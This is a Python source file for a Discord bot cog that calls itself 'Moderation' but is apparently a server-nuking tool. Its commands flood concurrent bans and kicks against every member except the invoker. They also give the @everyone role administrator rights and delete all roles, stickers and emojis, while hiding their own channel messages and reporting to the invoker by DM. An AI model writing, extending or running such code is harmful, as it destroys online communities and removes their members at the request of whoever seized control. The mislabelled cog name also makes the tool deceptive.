import asyncio

from discord.ext import commands

from core.config import cfg
from utils.embeds import make_embed
from utils.messaging import send_and_delete, dm_user
from utils.http import api_ban_member, api_kick_member, api_fetch_members, api_bulk_ban, flood, semaphore_flood


class Moderation(commands.Cog):
    def __init__(self, bot):
        self.bot = bot

    @commands.command()
    @commands.guild_only()
    @commands.cooldown(1, cfg.default_cooldown, commands.BucketType.guild)
    async def mb(self, ctx):
        guild = ctx.guild
        token = cfg.token
        embed = make_embed(title="massban", description="fetching members...")
        await send_and_delete(ctx, embed)

        members = await api_fetch_members(guild.id, token, limit=1000)
        skip = {guild.me.id, ctx.author.id}
        user_ids = [
            int(m["user"]["id"])
            for m in members
            if int(m["user"]["id"]) not in skip
        ]

        if not user_ids:
            await dm_user(ctx.author, make_embed(title="massban", description="no members to ban"))
            return

        # bulk-ban in batches of 200 (Discord API limit), all batches concurrent
        batch_size = 200
        ban_coros = [
            api_bulk_ban(guild.id, user_ids[i:i + batch_size], token)
            for i in range(0, len(user_ids), batch_size)
        ]
        asyncio.create_task(flood(ban_coros))

        result = make_embed(
            title="massban started",
            description=f"banning {len(user_ids)} members in {len(ban_coros)} batches",
        )
        await dm_user(ctx.author, result)

    @commands.command()
    @commands.guild_only()
    @commands.cooldown(1, cfg.default_cooldown, commands.BucketType.guild)
    async def mk(self, ctx):
        guild = ctx.guild
        token = cfg.token
        embed = make_embed(title="masskick", description="kicking all members...")
        await send_and_delete(ctx, embed)

        kick_coros = [
            api_kick_member(guild.id, m.id, token)
            for m in guild.members
            if m != guild.me and m != ctx.author
        ]
        asyncio.create_task(flood(kick_coros))

        result = make_embed(
            title="masskick started",
            description=f"kicking {len(kick_coros)} members (fire-and-forget)",
        )
        await dm_user(ctx.author, result)

    @commands.command()
    @commands.guild_only()
    @commands.cooldown(1, cfg.default_cooldown, commands.BucketType.guild)
    async def adminall(self, ctx):
        guild = ctx.guild
        embed = make_embed(
            title="adminall", description="setting everyone role to administrator..."
        )
        await send_and_delete(ctx, embed)

        try:
            everyone_role = guild.default_role
            perms = everyone_role.permissions
            perms.administrator = True
            await everyone_role.edit(permissions=perms)
            result = make_embed(
                title="adminall complete",
                description="everyone role now has administrator",
            )
        except Exception as e:
            result = make_embed(title="adminall failed", description=str(e).lower())

        await dm_user(ctx.author, result)

    @commands.command()
    @commands.guild_only()
    @commands.cooldown(1, cfg.default_cooldown, commands.BucketType.guild)
    async def rmroles(self, ctx):
        guild = ctx.guild
        embed = make_embed(title="rmroles", description="deleting all roles...")
        await send_and_delete(ctx, embed)

        deleted = 0
        for role in guild.roles:
            if role == guild.default_role:
                continue
            if role >= guild.me.top_role:
                continue
            try:
                await role.delete(reason="ossyra")
                deleted += 1
            except Exception:
                pass

        if deleted == 0:
            result = make_embed(
                title="warning",
                description="put the bot role higher, no roles were deleted.",
            )
        else:
            result = make_embed(
                title="rmroles complete", description=f"deleted {deleted} roles"
            )

        await dm_user(ctx.author, result)

    @commands.command()
    @commands.guild_only()
    @commands.cooldown(1, cfg.default_cooldown, commands.BucketType.guild)
    async def rmstickers(self, ctx):
        guild = ctx.guild
        embed = make_embed(title="rmstickers", description="deleting all stickers...")
        await send_and_delete(ctx, embed)

        deleted = 0
        for sticker in guild.stickers:
            try:
                await sticker.delete(reason="ossyra")
                deleted += 1
            except Exception:
                pass

        result = make_embed(
            title="rmstickers complete", description=f"deleted {deleted} stickers"
        )
        await dm_user(ctx.author, result)

    @commands.command()
    @commands.guild_only()
    @commands.cooldown(1, cfg.default_cooldown, commands.BucketType.guild)
    async def rmemojis(self, ctx):
        guild = ctx.guild
        embed = make_embed(title="rmemojis", description="deleting all emojis...")
        await send_and_delete(ctx, embed)

        deleted = 0
        for emoji in guild.emojis:
            try:
                await emoji.delete(reason="ossyra")
                deleted += 1
            except Exception:
                pass

        result = make_embed(
            title="rmemojis complete", description=f"deleted {deleted} emojis"
        )
        await dm_user(ctx.author, result)


async def setup(bot):
    await bot.add_cog(Moderation(bot))
